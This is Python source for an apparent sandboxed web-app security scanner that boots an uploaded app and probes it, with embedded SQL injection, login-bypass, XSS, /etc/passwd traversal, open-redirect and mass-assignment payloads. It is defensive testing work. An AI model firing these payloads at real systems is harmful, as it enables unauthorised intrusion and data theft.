"""Red-team engine: actually hack the uploaded app, in a sandbox, and note everything.

Wave 13 proved sink patterns in isolation. Wave 14 goes further: Shield boots
the *uploaded application itself* inside a throwaway copy (isolated
subprocess / loopback-only node server, scrubbed environment, hard timeouts,
no external network), maps its attack surface, and fires real attack probes
at the real code — unauthenticated access to protected pages, SQL injection
(error- and boolean-based), reflected XSS, path traversal, open redirects,
login bypass, mass assignment, verbose errors, CORS credential reflection,
cookie-flag and rate-limit checks.

Every probe is recorded in an attack journal ("notes everything"): probe,
target, payload, response status and evidence snippet. Proved exploits
become findings with the request/response evidence attached. If the app
cannot be booted in the sandbox (missing framework, import-time hangs,
Django project layout, ...), the journal says exactly why instead of
guessing — static lanes still cover the code.

Safety invariants: the uploaded tree is copied to a temp dir; probes only
ever talk to the in-process WSGI/test client or 127.0.0.1 on an ephemeral
port; the child environment carries no secrets; total budget is capped;
the sandbox is always deleted afterwards.
"""

from __future__ import annotations

import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
from pathlib import Path

BUDGET_S = 55
MAX_ROUTES = 12
MAX_JOURNAL = 80
COPY_MAX_BYTES = 60 * 1024 * 1024

_PY_ROUTE = re.compile(
    r"(?:@\w+\.(?:route|get|post|put|patch|delete|api_route)\s*\(\s*['\"]([^'\"]+)['\"]"
    r"|path\s*\(\s*['\"]([^'\"]*)['\"]|url\s*\(\s*r?['\"]([^'\"]+)['\"]|"
    r"add_url_rule\s*\(\s*['\"]([^'\"]+)['\"])")
_JS_ROUTE = re.compile(r"(?:app|router|server)\.(get|post|put|patch|delete|all)\s*\(\s*['\"]([^'\"]+)['\"]")
_RAW_ROUTE = re.compile(
    r"(?:pathname|path|PATH_INFO|req\.path|request\.path|req\.url|request\.url|url\.path)\s*(?:===|==|!=)\s*['\"](/[^'\"]*)['\"]"
    r"|(?:startswith|startsWith)\s*\(\s*['\"](/[^'\"]*/)['\"]")
_PROTECTED_HINT = re.compile(r"(?i)admin|account|settings|profile|billing|dashboard|manage|internal|private")
_AUTH_HINT = re.compile(r"(?i)login_required|auth|jwt|bearer|session|permission|guard")


def _read(path: Path, limit: int = 400_000) -> str:
    try:
        return path.read_text(encoding="utf-8", errors="ignore")[:limit]
    except OSError:
        return ""


def attack_surface(root: Path) -> dict:
    """Map routes, entrypoints and auth hints from the source tree."""
    routes: list[dict] = []
    py_entries: list[str] = []
    node_entries: list[str] = []
    seen: set[tuple[str, str]] = set()
    try:
        files = sorted(root.rglob("*"))
    except OSError:
        files = []
    for path in files:
        if not path.is_file() or path.is_symlink():
            continue
        rel = path.relative_to(root).as_posix()
        parts = rel.lower().split("/")
        if any(p in {"node_modules", ".git", "__pycache__", ".venv", "venv", "dist", "build"} for p in parts):
            continue
        suffix = path.suffix.lower()
        if suffix not in {".py", ".js", ".ts", ".mjs", ".cjs"} or path.stat().st_size > 1_500_000:
            continue
        text = _read(path)
        if not text:
            continue
        for m in _PY_ROUTE.finditer(text):
            route_path = next((g for g in m.groups() if g), "")
            if not route_path:
                continue
            route_path = "/" + route_path.strip("/")
            key = ("GET", route_path)
            if key in seen:
                continue
            seen.add(key)
            before = text[max(0, m.start() - 400):m.start()]
            routes.append({
                "method": "GET", "path": route_path, "file": rel,
                "auth_hint": bool(_AUTH_HINT.search(before)),
                "protected_hint": bool(_PROTECTED_HINT.search(route_path)),
            })
        for m in _RAW_ROUTE.finditer(text):
            route_path = next((g for g in m.groups() if g), "")
            if not route_path:
                continue
            if route_path.endswith("/") and "startswith" in m.group(0):
                route_path = route_path + "<id>"
            window = text[max(0, m.start() - 120):m.end() + 40]
            method = "POST" if '"POST"' in window or "'POST'" in window else "GET"
            key = (method, route_path)
            if key in seen:
                continue
            seen.add(key)
            routes.append({
                "method": method, "path": route_path, "file": rel,
                "auth_hint": bool(_AUTH_HINT.search(text[max(0, m.start() - 400):m.start()])),
                "protected_hint": bool(_PROTECTED_HINT.search(route_path)),
            })
        for m in _JS_ROUTE.finditer(text):
            method, route_path = m.group(1).upper(), m.group(2)
            key = (method, route_path)
            if key in seen:
                continue
            seen.add(key)
            routes.append({
                "method": method, "path": route_path, "file": rel,
                "auth_hint": False,
                "protected_hint": bool(_PROTECTED_HINT.search(route_path)),
            })
        name = path.name.lower()
        if suffix == ".py" and name in {"app.py", "main.py", "server.py", "wsgi.py", "run.py", "application.py"}:
            if re.search(r"Flask\(|FastAPI\(|def application|application\s*=|app\s*=\s*Flask|wsgi_app", text):
                py_entries.append(rel)
        if suffix == ".py" and name == "__init__.py":
            # app-factory packages (e.g. Flask's tutorial flaskr): the
            # package itself is the entrypoint, boot() calls create_app().
            if re.search(r"def create_app\s*\(", text):
                py_entries.append(rel)
        if suffix in {".js", ".mjs", ".cjs"} and name in {"server.js", "index.js", "app.js", "main.js"}:
            if "listen(" in text:
                node_entries.append(rel)
    routes.sort(key=lambda r: (not r["protected_hint"], r["path"]))
    return {
        "routes": routes[:MAX_ROUTES],
        "routes_found": len(routes),
        "python_entries": py_entries,
        "node_entries": node_entries,
        "django": any(p.name == "manage.py" for p in root.rglob("manage.py")) if root.is_dir() else False,
    }


def _copy_app(root: Path, dest: Path) -> bool:
    ignore = shutil.ignore_patterns("node_modules", ".git", "__pycache__", ".venv", "venv",
                                    "dist", "build", "*.pyc", ".pytest_cache")
    try:
        shutil.copytree(root, dest, ignore=ignore)
    except (OSError, shutil.Error):
        return False
    total = 0
    for p in dest.rglob("*"):
        if p.is_file():
            total += p.stat().st_size
            if total > COPY_MAX_BYTES:
                return False
    return True


_PY_PROBE = r'''
import io, json, sys, traceback
from urllib.parse import urlparse, parse_qs, unquote

surface = json.load(open("surface.json", encoding="utf-8"))
journal = []

def note(probe, method, target, payload, status, verdict, evidence):
    journal.append({"probe": probe, "method": method, "target": target,
                    "payload": payload[:120], "status": status,
                    "verdict": verdict, "evidence": evidence[:300]})

def finish(extra=None):
    out = {"journal": journal, "kind": KIND}
    if extra:
        out.update(extra)
    print("REDTEAM_JSON:" + json.dumps(out))
    sys.stdout.flush()

KIND = "unknown"
req = None

def boot():
    global req, KIND
    import importlib, os
    sys.path.insert(0, ".")
    errors = []
    cands = surface.get("python_candidates") or []
    if cands:
        items = [(c.get("path") or "", c.get("module") or "") for c in cands]
    else:
        items = [("", m) for m in surface.get("python_modules", [])]
    for prefix, modname in items:
        if prefix:
            pref = os.path.join(".", prefix)
            if pref not in sys.path:
                sys.path.insert(0, pref)
        try:
            mod = importlib.import_module(modname)
        except Exception as exc:
            errors.append(modname + ": " + type(exc).__name__)
            continue
        obj = None
        for attr in ("application", "app", "wsgi_app"):
            cand = getattr(mod, attr, None)
            if cand is not None:
                obj = cand
                break
        if obj is None:
            factory = getattr(mod, "create_app", None)
            if callable(factory):
                try:
                    obj = factory()
                except Exception as exc:
                    errors.append(modname + ".create_app: " + type(exc).__name__)
                    continue
        if obj is None:
            continue
        # Flask-style test client
        if hasattr(obj, "test_client"):
            KIND = "flask"
            client = obj.test_client()
            def freq(method, path, headers=None, data=None, ctype=None):
                kw = {"method": method, "headers": headers or {}, "follow_redirects": False}
                if data is not None:
                    kw["data"] = data
                    if ctype:
                        kw["content_type"] = ctype
                r = client.open(path, **kw)
                hdrs = {}
                for k, v in r.headers:
                    hdrs[k.lower()] = v
                return r.status_code, hdrs, r.get_data(as_text=True)
            req = freq
            return True
        # FastAPI / Starlette via TestClient when available
        if type(obj).__name__ in ("FastAPI", "Starlette"):
            try:
                from fastapi.testclient import TestClient
            except Exception:
                try:
                    from starlette.testclient import TestClient
                except Exception:
                    errors.append(modname + ": no TestClient available")
                    continue
            KIND = "fastapi"
            client = TestClient(obj, raise_server_exceptions=False)
            def areq(method, path, headers=None, data=None, ctype=None):
                kw = {"headers": headers or {}}
                if data is not None:
                    kw["content"] = data
                    if ctype:
                        kw["headers"] = dict(kw["headers"]); kw["headers"]["Content-Type"] = ctype
                r = client.request(method, path, **kw)
                hdrs = {k.lower(): v for k, v in r.headers.items()}
                return r.status_code, hdrs, r.text
            req = areq
            return True
        # plain WSGI callable (hand-rolled client, zero deps)
        if callable(obj):
            KIND = "wsgi"
            from wsgiref.util import setup_testing_defaults
            def wreq(method, path, headers=None, data=None, ctype=None):
                parsed = urlparse(path)
                env = {}
                setup_testing_defaults(env)
                body = data.encode() if isinstance(data, str) else (data or b"")
                env.update({
                    "REQUEST_METHOD": method,
                    "PATH_INFO": unquote(parsed.path) or "/",
                    "QUERY_STRING": parsed.query or "",
                    "CONTENT_LENGTH": str(len(body)),
                    "wsgi.input": io.BytesIO(body),
                })
                if ctype:
                    env["CONTENT_TYPE"] = ctype
                for k, v in (headers or {}).items():
                    env["HTTP_" + k.upper().replace("-", "_")] = v
                captured = {}
                def sr(status, hdrs, exc=None):
                    captured["status"] = int(status.split()[0])
                    captured["headers"] = {k.lower(): v for k, v in hdrs}
                chunks = obj(env, sr)
                try:
                    text = b"".join(chunks).decode("utf-8", "replace")
                except Exception:
                    text = ""
                if hasattr(chunks, "close"):
                    try: chunks.close()
                    except Exception: pass
                return captured.get("status", 0), captured.get("headers", {}), text
            req = wreq
            return True
    finish({"boot_error": "; ".join(errors)[:400] or "no importable app object found"})
    return False

SQL_ERR = ("sql syntax", "sqlite3.", "operationalerror", "you have an error in your sql",
           "postgresql", "ora-", "mysql", "syntax error", "unclosed quotation",
           "dynamic sql", "pg::", "psycopg2", "sqlalchemy.exc")
TRACE = ("traceback (most recent call last)", "file \"", "exception in thread", "internal server error")

def body_has(text, needles):
    low = text.lower()
    return any(n in low for n in needles)

def substitute_params(path):
    out = path
    out = out.replace("<int:id>", "1").replace("<id>", "1").replace("<string:id>", "1")
    out = out.replace("{id}", "1").replace("<uuid:id>", "1")
    import re as _re
    out = _re.sub(r"<[^>]+>", "1", out)
    out = _re.sub(r"\{[^}]+\}", "1", out)
    out = _re.sub(r":\w+", "1", out)
    return out

def with_id(raw, value):
    import re as _re3
    out = _re3.sub(r"<[^>]+>", value, raw)
    out = _re3.sub(r"\{[^}]+\}", value, out)
    out = _re3.sub(r":\w+", value, out)
    return out

def run_probes(surface):
    routes = surface.get("routes", [])
    # --- root: headers + cookies + CORS -----------------------------------
    try:
        status, headers, body = req("GET", "/")
        missing = [h for h in ("content-security-policy", "x-frame-options", "strict-transport-security")
                   if h not in headers]
        note("security-headers", "GET", "/", "", status,
             "info" if not missing else "suspected",
             ("headers present: " + ", ".join(h for h in ("content-security-policy", "x-frame-options", "strict-transport-security") if h in headers))
             if not missing else ("missing on /: " + ", ".join(missing)))
        cookie = headers.get("set-cookie", "")
        if cookie:
            flags = [f for f in ("httponly", "secure", "samesite") if f not in cookie.lower()]
            first = cookie.split(";")[0]
            name = first.split("=")[0].strip().lower()
            if any(k in name for k in ("sess", "auth", "token", "sid")) and flags:
                note("cookie-flags", "GET", "/", "Set-Cookie inspection", status, "proved",
                     "session-like cookie '" + name + "' set without: " + ", ".join(flags) + " -> " + cookie[:120])
            else:
                note("cookie-flags", "GET", "/", "Set-Cookie inspection", status, "info",
                     "Set-Cookie: " + cookie[:160])
        status2, headers2, _b = req("GET", "/", headers={"Origin": "https://evil.example"})
        acao = headers2.get("access-control-allow-origin", "")
        acac = headers2.get("access-control-allow-credentials", "")
        if acao == "https://evil.example" and acac.lower() == "true":
            note("cors-credentials-reflection", "GET", "/", "Origin: https://evil.example", status2, "proved",
                 "Access-Control-Allow-Origin reflects arbitrary Origin with credentials allowed")
        elif acao == "*":
            note("cors-credentials-reflection", "GET", "/", "Origin: https://evil.example", status2, "suspected",
                 "Access-Control-Allow-Origin: * (wildcard)")
        else:
            note("cors-credentials-reflection", "GET", "/", "Origin: https://evil.example", status2, "clean", "no credential reflection")
    except Exception as exc:
        note("security-headers", "GET", "/", "", 0, "info", "probe error: " + type(exc).__name__)
    # --- unauthenticated access to protected-looking routes ----------------
    for route in routes:
        if not (route.get("protected_hint") or route.get("auth_hint")):
            continue
        path = substitute_params(route["path"])
        try:
            status, _h, body = req("GET", path)
        except Exception:
            continue
        if status == 200:
            dataish = body_has(body, ("admin", "@", "role", "password", "token", "account", "dashboard", "welcome back"))
            note("unauthenticated-protected-route", "GET", path, "(no credentials sent)", status,
                 "proved" if dataish else "suspected",
                 "HTTP 200 without any session: " + " ".join(body.split())[:160])
        else:
            note("unauthenticated-protected-route", "GET", path, "(no credentials sent)", status, "clean",
                 "HTTP " + str(status) + " without credentials")
    # --- generic GET probes on every route ---------------------------------
    param_names = ["q", "search", "name", "id", "query"]
    for route in routes:
        path = substitute_params(route["path"])
        is_list = route.get("method", "GET") == "GET"
        if not is_list:
            continue
        # SQL injection (error based)
        for pname in param_names[:3]:
            try:
                status, _h, body = req("GET", path + "?" + pname + "=%27")
            except Exception:
                continue
            if body_has(body, SQL_ERR):
                note("sql-injection-error", "GET", path, pname + "='", status, "proved",
                     "database error leaked in response: " + " ".join(body.split())[:180])
                break
        # reflected XSS
        xss = "<svg onload=alert(1337)>"
        try:
            status, _h, body = req("GET", path + "?q=" + xss)
            if xss in body:
                note("reflected-xss", "GET", path, "q=<svg onload=alert(1337)>", status, "proved",
                     "payload reflected unescaped in response body")
        except Exception:
            pass
        # open redirect
        for pname in ("next", "redirect", "return", "url", "to"):
            try:
                status, headers, _b = req("GET", path + "?" + pname + "=https://evil.example/phish")
            except Exception:
                continue
            loc = headers.get("location", "")
            if loc == "https://evil.example/phish":
                note("open-redirect", "GET", path, pname + "=https://evil.example/phish", status, "proved",
                     "Location header echoes attacker-controlled target")
                break
        # path traversal on file-ish routes (and a light pass elsewhere)
        if any(k in path.lower() for k in ("file", "download", "page", "template", "static", "doc")):
            for payload in ("../../../etc/passwd", "....//....//etc/passwd", "..%2f..%2fetc%2fpasswd"):
                try:
                    status, _h, body = req("GET", path + "?path=" + payload)
                except Exception:
                    continue
                if "root:" in body and ":/" in body:
                    note("path-traversal", "GET", path, "path=" + payload, status, "proved",
                         "response contains /etc/passwd content (root: entries)")
                    break
        # verbose errors
        try:
            status, _h, body = req("GET", path + "?id=%27%20OR%20%27x%27") if "{" not in path and "<" not in path else (0, {}, "")
            if status >= 500 and body_has(body, TRACE):
                note("verbose-error-pages", "GET", path, "malformed input", status, "proved",
                     "stack trace in response: " + " ".join(body.split())[:160])
        except Exception:
            pass
    # --- boolean SQLi on path-param routes ---------------------------------
    for route in routes:
        raw = route["path"]
        if not any(c in raw for c in ("<", "{", ":")):
            continue
        base = substitute_params(raw)
        try:
            s1, _h, b1 = req("GET", base)
            hacked = base.rsplit("/", 1)[0] + "/1%20AND%201=1"
            broken = base.rsplit("/", 1)[0] + "/1%20AND%201=2"
            s2, _h2, b2 = req("GET", hacked)
            s3, _h3, b3 = req("GET", broken)
        except Exception:
            continue
        n1 = " ".join(b1.split()); n2 = " ".join(b2.split()); n3 = " ".join(b3.split())
        if n2 != n3 and s2 == s1:
            note("sql-injection-boolean", "GET", base, "id: 1 AND 1=1 vs 1 AND 1=2", s1, "proved",
                 "true/false payloads diverge (" + str(len(n2)) + " vs " + str(len(n3)) + " chars) — predicate reaches SQL")
    # --- login bypass --------------------------------------------------------
    for route in routes:
        if not any(k in route["path"].lower() for k in ("login", "signin", "sign-in", "auth")):
            continue
        for payload_user, payload_pw in (("' OR '1'='1' -- ", "x"), ("admin'--", "x")):
            try:
                data = "user=" + payload_user + "&pass=" + payload_pw + "&username=" + payload_user + "&password=" + payload_pw + "&email=" + payload_user
                status, _h, body = req("POST", route["path"], data=data,
                                         ctype="application/x-www-form-urlencoded")
            except Exception:
                continue
            low = body.lower()
            if status == 200 and not any(k in low for k in ("failed", "invalid", "incorrect", "denied")):
                note("login-bypass-sqli", "POST", route["path"], "user=" + payload_user, status, "proved",
                     "SQLi login accepted: " + " ".join(body.split())[:160])
                break
        # rate limiting: burst of failures
        try:
            statuses = []
            for _i in range(15):
                s, _h, _b = req("POST", route["path"], data="user=x&pass=y&username=x&password=y",
                                ctype="application/x-www-form-urlencoded")
                statuses.append(s)
            if statuses and all(s == statuses[0] for s in statuses):
                note("login-rate-limit-absent", "POST", route["path"], "15 failed attempts, no delay/lockout observed", statuses[0], "suspected",
                     "15 rapid failed logins all answered identically - no throttling signal")
        except Exception:
            pass
    # --- mass assignment ------------------------------------------------------
    for route in routes:
        if route.get("method") == "GET":
            continue
        if not any(k in route["path"].lower() for k in ("user", "register", "signup", "account", "create")):
            continue
        try:
            payload = json.dumps({"name": "redteam-probe", "username": "redteam-probe",
                                  "role": "admin", "isAdmin": True, "admin": True})
            status, _h, body = req("POST", route["path"], data=payload, ctype="application/json")
        except Exception:
            continue
        if '"admin"' in body.lower() or '"isadmin": true' in body.lower().replace(" ", ""):
            note("mass-assignment", "POST", route["path"], json.dumps({"role": "admin", "isAdmin": True}), status, "proved",
                 "server echoed/stored attacker-set privileged fields: " + body[:180])
    # --- chaos mutations: "what happens if we do THIS?" ----------------------
    huge = "A" * 200000
    for route in routes:
        path = substitute_params(route["path"])
        method = route.get("method", "GET")
        try:
            if method == "GET":
                s, _h, b = req("GET", path + "?q=" + huge)
            else:
                s, _h, b = req("POST", path, data=huge, ctype="text/plain")
            if s >= 500 and (body_has(b, TRACE) or body_has(b, SQL_ERR)):
                note("chaos-crash-on-huge-input", method, path, "200k-char input", s, "proved",
                     "huge input produced a leaky HTTP " + str(s) + ": " + " ".join(b.split())[:150])
            elif s >= 500:
                note("chaos-crash-on-huge-input", method, path, "200k-char input", s, "suspected",
                     "huge input returned HTTP " + str(s) + " (expected a clean 400/413)")
        except Exception:
            note("chaos-crash-on-huge-input", method, path, "200k-char input", 0, "suspected",
                 "app stopped answering under a huge input (hang or crash)")
        try:
            if method == "GET":
                s, _h, b = req("GET", path + "?q=%00%ff%fe")
            else:
                s, _h, b = req("POST", path, data="q=%00%ff", ctype="application/x-www-form-urlencoded")
            if s >= 500 and body_has(b, TRACE):
                note("chaos-null-bytes", method, path, "NUL/invalid-UTF8 bytes", s, "proved",
                     "binary garbage crashed the handler with a leaked stack trace")
        except Exception:
            pass
        if method == "GET":
            try:
                s, _h, b = req("GET", path + "?q=first&q=second&q=third")
                if s >= 500:
                    note("chaos-param-pollution", "GET", path, "q=a&q=b&q=c (duplicate params)", s, "suspected",
                         "duplicate parameters produced HTTP " + str(s))
            except Exception:
                pass
            try:
                s, _h, b = req("POST", path, data="q=chaos", ctype="application/x-www-form-urlencoded")
                if s == 200 and any(k in path.lower() for k in ("delete", "update", "create", "admin", "user", "remove", "edit")):
                    note("chaos-method-swap", "POST", path, "POST sent to a GET route", s, "suspected",
                         "state-changing-looking GET route answered POST with 200")
            except Exception:
                pass
        if any(c in route["path"] for c in ("<", "{", ":")):
            for bad_id in ("-1", "99999999999999999999999", "0"):
                try:
                    s, _h, b = req("GET", with_id(route["path"], bad_id))
                except Exception:
                    continue
                if s >= 500 and (body_has(b, TRACE) or body_has(b, SQL_ERR)):
                    note("chaos-boundary-ids", "GET", with_id(route["path"], bad_id), "id=" + bad_id, s, "proved",
                         "boundary id leaked an internal error: " + " ".join(b.split())[:150])
                    break
        if method != "GET":
            for probe_name, payload, ctype, label in [
                ("chaos-malformed-json", "{not json!!", "application/json", "malformed JSON body"),
                ("chaos-missing-fields", "{}", "application/json", "empty JSON object (every field missing)"),
                ("chaos-wrong-types", json.dumps({"q": [1, 2, 3], "id": {"x": 1}, "name": 42, "price": "free", "count": "many"}), "application/json", "wrong-typed fields (arrays/objects where scalars belong)"),
            ]:
                try:
                    s, _h, b = req("POST", path, data=payload, ctype=ctype)
                except Exception:
                    note(probe_name, "POST", path, label, 0, "suspected", "app stopped answering on " + label)
                    continue
                if s >= 500 and (body_has(b, TRACE) or body_has(b, SQL_ERR)):
                    note(probe_name, "POST", path, label, s, "proved",
                         label + " leaked an internal error: " + " ".join(b.split())[:150])
                elif s >= 500:
                    note(probe_name, "POST", path, label, s, "suspected",
                         label + " returned HTTP " + str(s) + " (should be a clean 400)")
    # --- method probing --------------------------------------------------------
    try:
        status, headers, _b = req("TRACE", "/")
        if status == 200:
            note("http-trace-enabled", "TRACE", "/", "", status, "suspected", "TRACE answered 200")
    except Exception:
        pass
    finish({"probes_run": len(journal)})

try:
    if boot():
        run_probes(surface)
except Exception as exc:
    try:
        finish({"boot_error": "probe harness: " + type(exc).__name__})
    except Exception:
        print("REDTEAM_JSON:" + json.dumps({"journal": journal, "kind": KIND}))
'''

_NODE_PROBE = r'''
const fs = require("fs");
const http = require("http");
const surface = JSON.parse(fs.readFileSync(process.argv[2], "utf8"));
const port = Number(process.argv[3]);
const journal = [];
function note(probe, method, target, payload, status, verdict, evidence) {
  journal.push({probe, method, target, payload: String(payload).slice(0, 120), status, verdict, evidence: String(evidence).slice(0, 300)});
}
function req(method, path, headers, body) {
  return new Promise((resolve) => {
    const r = http.request({host: "127.0.0.1", port, path, method, headers: headers || {}}, (res) => {
      let data = "";
      res.on("data", (c) => { data += c; if (data.length > 8000) r.destroy(); });
      res.on("end", () => resolve({status: res.statusCode, headers: res.headers, body: data}));
    });
    r.on("error", () => resolve({status: 0, headers: {}, body: ""}));
    r.setTimeout(4000, () => { r.destroy(); resolve({status: 0, headers: {}, body: ""}); });
    if (body) r.write(body);
    r.end();
  });
}
const SQL_ERR = ["sql syntax", "sqlite", "operationalerror", "you have an error", "postgresql", "ora-", "syntax error"];
(async () => {
  let r = await req("GET", "/");
  const missing = ["content-security-policy", "x-frame-options", "strict-transport-security"].filter(h => !(h in r.headers));
  note("security-headers", "GET", "/", "", r.status, missing.length ? "suspected" : "info",
       missing.length ? ("missing on /: " + missing.join(", ")) : "security headers present");
  for (const route of surface.routes || []) {
    const p = route.path.replace(/:[^/]+/g, "1").replace(/\{[^}]+\}/g, "1");
    if (route.protected_hint || route.auth_hint) {
      r = await req("GET", p);
      const dataish = /admin|role|password|token|account|dashboard|@/.test(r.body.toLowerCase());
      note("unauthenticated-protected-route", "GET", p, "(no credentials sent)", r.status,
           r.status === 200 ? (dataish ? "proved" : "suspected") : "clean",
           r.status === 200 ? ("HTTP 200 without session: " + r.body.split(/\s+/).join(" ").slice(0, 160)) : ("HTTP " + r.status + " without credentials"));
    }
    if (route.method === "GET" || !route.method) {
      const xss = "<svg onload=alert(1337)>";
      r = await req("GET", p + "?q=" + encodeURIComponent(xss));
      if (r.body.includes(xss)) note("reflected-xss", "GET", p, "q=<svg onload=alert(1337)>", r.status, "proved", "payload reflected unescaped");
      r = await req("GET", p + "?q=%27");
      if (SQL_ERR.some(s => r.body.toLowerCase().includes(s))) note("sql-injection-error", "GET", p, "q='", r.status, "proved", "database error leaked: " + r.body.split(/\s+/).join(" ").slice(0, 180));
      if (/file|download|page|doc/.test(p.toLowerCase())) {
        r = await req("GET", p + "?path=" + encodeURIComponent("../../../etc/passwd"));
        if (r.body.includes("root:") && r.body.includes(":/")) note("path-traversal", "GET", p, "path=../../../etc/passwd", r.status, "proved", "response contains /etc/passwd content");
      }
      r = await req("GET", p + "?next=https://evil.example/phish");
      if (r.headers.location === "https://evil.example/phish") note("open-redirect", "GET", p, "next=https://evil.example/phish", r.status, "proved", "Location echoes attacker target");
      r = await req("GET", p + "?q=" + "A".repeat(100000));
      if (r.status >= 500) note("chaos-crash-on-huge-input", "GET", p, "100k-char input", r.status, "suspected", "huge input returned HTTP " + r.status + " (expected a clean 400/413)");
      if (r.status === 0) note("chaos-crash-on-huge-input", "GET", p, "100k-char input", 0, "suspected", "server stopped answering under a huge input");
    }
    if (route.method && route.method !== "GET") {
      r = await req("POST", p, {"Content-Type": "application/json"}, "{not json!!");
      if (r.status >= 500) note("chaos-malformed-json", "POST", p, "malformed JSON body", r.status, "suspected", "malformed JSON returned HTTP " + r.status + " (should be a clean 400)");
      r = await req("POST", p, {"Content-Type": "application/json"}, "{}");
      if (r.status >= 500) note("chaos-missing-fields", "POST", p, "empty JSON object (every field missing)", r.status, "suspected", "missing fields returned HTTP " + r.status + " (should be a clean 400/422)");
    }
  }
  console.log("REDTEAM_JSON:" + JSON.stringify({journal, kind: "node"}));
})();
'''

_FINDING_META = {
    "sql-injection-error": ("SQL injection (error-based, proved live)", "critical", "CWE-89",
        "The database leaked an error for a single-quote probe — the query is built from input. Prove it further with boolean/time payloads, then parameterise every query."),
    "sql-injection-boolean": ("SQL injection (boolean-based, proved live)", "critical", "CWE-89",
        "True/false conditions changed the response — attacker input reaches the SQL predicate. Parameterise the query and whitelist identifiers."),
    "login-bypass-sqli": ("Login bypass via SQL injection (proved live)", "critical", "CWE-89",
        "A crafted username authenticated without valid credentials. Parameterise the auth query immediately and audit logs for prior use."),
    "reflected-xss": ("Reflected cross-site scripting (proved live)", "high", "CWE-79",
        "Attacker markup was reflected unescaped. Encode output for its context (HTML/JS/URL) and add a Content-Security-Policy."),
    "path-traversal": ("Path traversal reads arbitrary files (proved live)", "high", "CWE-22",
        "A ../ payload escaped the intended directory and returned file contents. Resolve paths and require containment under a base directory."),
    "unauthenticated-protected-route": ("Protected page reachable without login (proved live)", "high", "CWE-862",
        "The route answered 200 with no session. Enforce authentication (and object-level authorisation) server-side on every protected route."),
    "mass-assignment": ("Mass assignment sets privileged fields (proved live)", "high", "CWE-915",
        "The server accepted and stored role/admin fields from the request body. Bind only allow-listed fields; set roles server-side."),
    "open-redirect": ("Open redirect to attacker sites (proved live)", "medium", "CWE-601",
        "The redirect target came straight from the query string. Allow-list same-site relative paths only."),
    "cors-credentials-reflection": ("CORS reflects any origin with credentials (proved live)", "medium", "CWE-942",
        "Any site can read authenticated responses cross-origin. Reflect only allow-listed origins; never combine * with credentials."),
    "cookie-flags": ("Session cookie missing security flags (proved live)", "medium", "CWE-1004",
        "Add HttpOnly, Secure and SameSite to session cookies so scripts and plain HTTP cannot reach them."),
    "verbose-error-pages": ("Verbose errors leak internals (proved live)", "medium", "CWE-209",
        "Malformed input produced stack traces/database errors. Return generic errors to clients; log details server-side."),
    "security-headers": ("Missing security headers", "low", "CWE-693",
        "Add Content-Security-Policy, X-Frame-Options (or frame-ancestors), and HSTS on HTTPS responses."),
    "login-rate-limit-absent": ("Login throttling not observed", "low", "CWE-307",
        "15 rapid failed logins were answered identically with no delay. Add per-account/IP rate limiting and lockout/alerting."),
    "http-trace-enabled": ("HTTP TRACE method answered", "low", "CWE-693",
        "Disable TRACE (and unused methods) at the server/proxy layer."),
    "chaos-crash-on-huge-input": ("Crashes or leaks on huge input (chaos test)", "medium", "CWE-400",
        "Cap input sizes server-side (body-size limit, max_length) and answer oversized payloads with a clean 413/400 — never a 500."),
    "chaos-malformed-json": ("500s on malformed JSON instead of a clean 400 (chaos test)", "medium", "CWE-703",
        "Catch JSON decode errors at the boundary and return 400 with a generic message; tracebacks belong in server logs only."),
    "chaos-missing-fields": ("500s when request fields are missing (chaos test)", "medium", "CWE-703",
        "Validate required fields explicitly and answer 400/422 with field names — a missing field is a client error, not a crash."),
    "chaos-wrong-types": ("500s on wrong-typed fields (chaos test)", "medium", "CWE-704",
        "Validate types with a schema (e.g. pydantic/zod/manual isinstance checks) before use; wrong types should be a clean 400/422."),
    "chaos-boundary-ids": ("Leaks internals on boundary ids (chaos test)", "medium", "CWE-704",
        "Validate ids as bounded integers server-side (range + type) before they reach queries or file paths."),
    "chaos-param-pollution": ("Breaks on duplicate parameters (chaos test)", "low", "CWE-235",
        "Decide one value per parameter (first or last wins) and reject ambiguity consistently — duplicate params should never 500."),
    "chaos-null-bytes": ("Crashes on binary/NUL input (chaos test)", "medium", "CWE-158",
        "Decode input defensively (strict UTF-8 with errors handled) and reject NUL bytes at any file-path or query boundary."),
    "chaos-method-swap": ("Answers wrong HTTP methods on state routes (chaos test)", "low", "CWE-693",
        "Restrict each route to its intended methods and return 405 otherwise; GET must stay safe and side-effect free."),
}


def _journal_to_findings(journal: list[dict]) -> list[dict]:
    out: list[dict] = []
    seen_keys: set[tuple[str, str]] = set()
    proved_probes = {e.get("probe") for e in journal if e.get("verdict") == "proved"}
    for entry in journal:
        verdict = entry.get("verdict")
        if verdict not in ("proved", "suspected"):
            continue
        probe = entry.get("probe", "")
        target = entry.get("target") or ""
        key = (probe, target)
        if key in seen_keys:
            continue
        seen_keys.add(key)
        # A suspected unauthenticated-route hit adds no information when the
        # same probe already proved a protected route is wide open.
        if (verdict == "suspected" and probe == "unauthenticated-protected-route"
                and "unauthenticated-protected-route" in proved_probes):
            continue
        is_chaos = probe.startswith("chaos-")
        title, sev, cwe, fix = _FINDING_META.get(
            probe, (f"Red-team probe: {probe}", "medium", "", "Review the journal evidence and remediate."))
        if verdict == "suspected" and sev in ("critical", "high"):
            sev = "medium"
            title = title.replace("(proved live)", "(suspected live)")
        target = entry.get("target") or ""
        out.append({
            "title": title,
            "severity": sev,
            "cwe": cwe,
            "description": (
                (f"Loop (chaos tester) asked 'what happens if we do this?' against the running "
                 f"copy of this app in a sandbox and recorded the evidence below. Probe `{probe}`: "
                 f"{entry.get('method','')} {target} payload `{entry.get('payload','')}` → HTTP {entry.get('status')}. "
                 f"This was executed against the app's own code, not pattern-matched.")
                if is_chaos else
                (f"Shield (red team) attacked the running copy of this app in a sandbox with "
                 f"real payloads and recorded the evidence below. Probe `{probe}`: {entry.get('method','')} "
                 f"{target} payload `{entry.get('payload','')}` → HTTP {entry.get('status')}. "
                 f"This was executed against the app's own code, not pattern-matched.")
            ),
            "remediation_steps": fix,
            "category": "chaos" if is_chaos else "redteam",
            "_source": "chaos-tester" if is_chaos else "red-team",
            "confidence": "high" if verdict == "proved" else "medium",
            "evidence": f"`{entry.get('method','')} {target} → {entry.get('status')} | {entry.get('evidence','')}`",
            "analysis": f"Red-team journal entry `{probe}` verdict={verdict}. Payload: {entry.get('payload','')}.",
            "code_locations": [{"file": "", "start_line": 1, "snippet": f"{entry.get('method','')} {target}"}],
            "fix_rule": f"redteam:{probe}",
        })
    return out


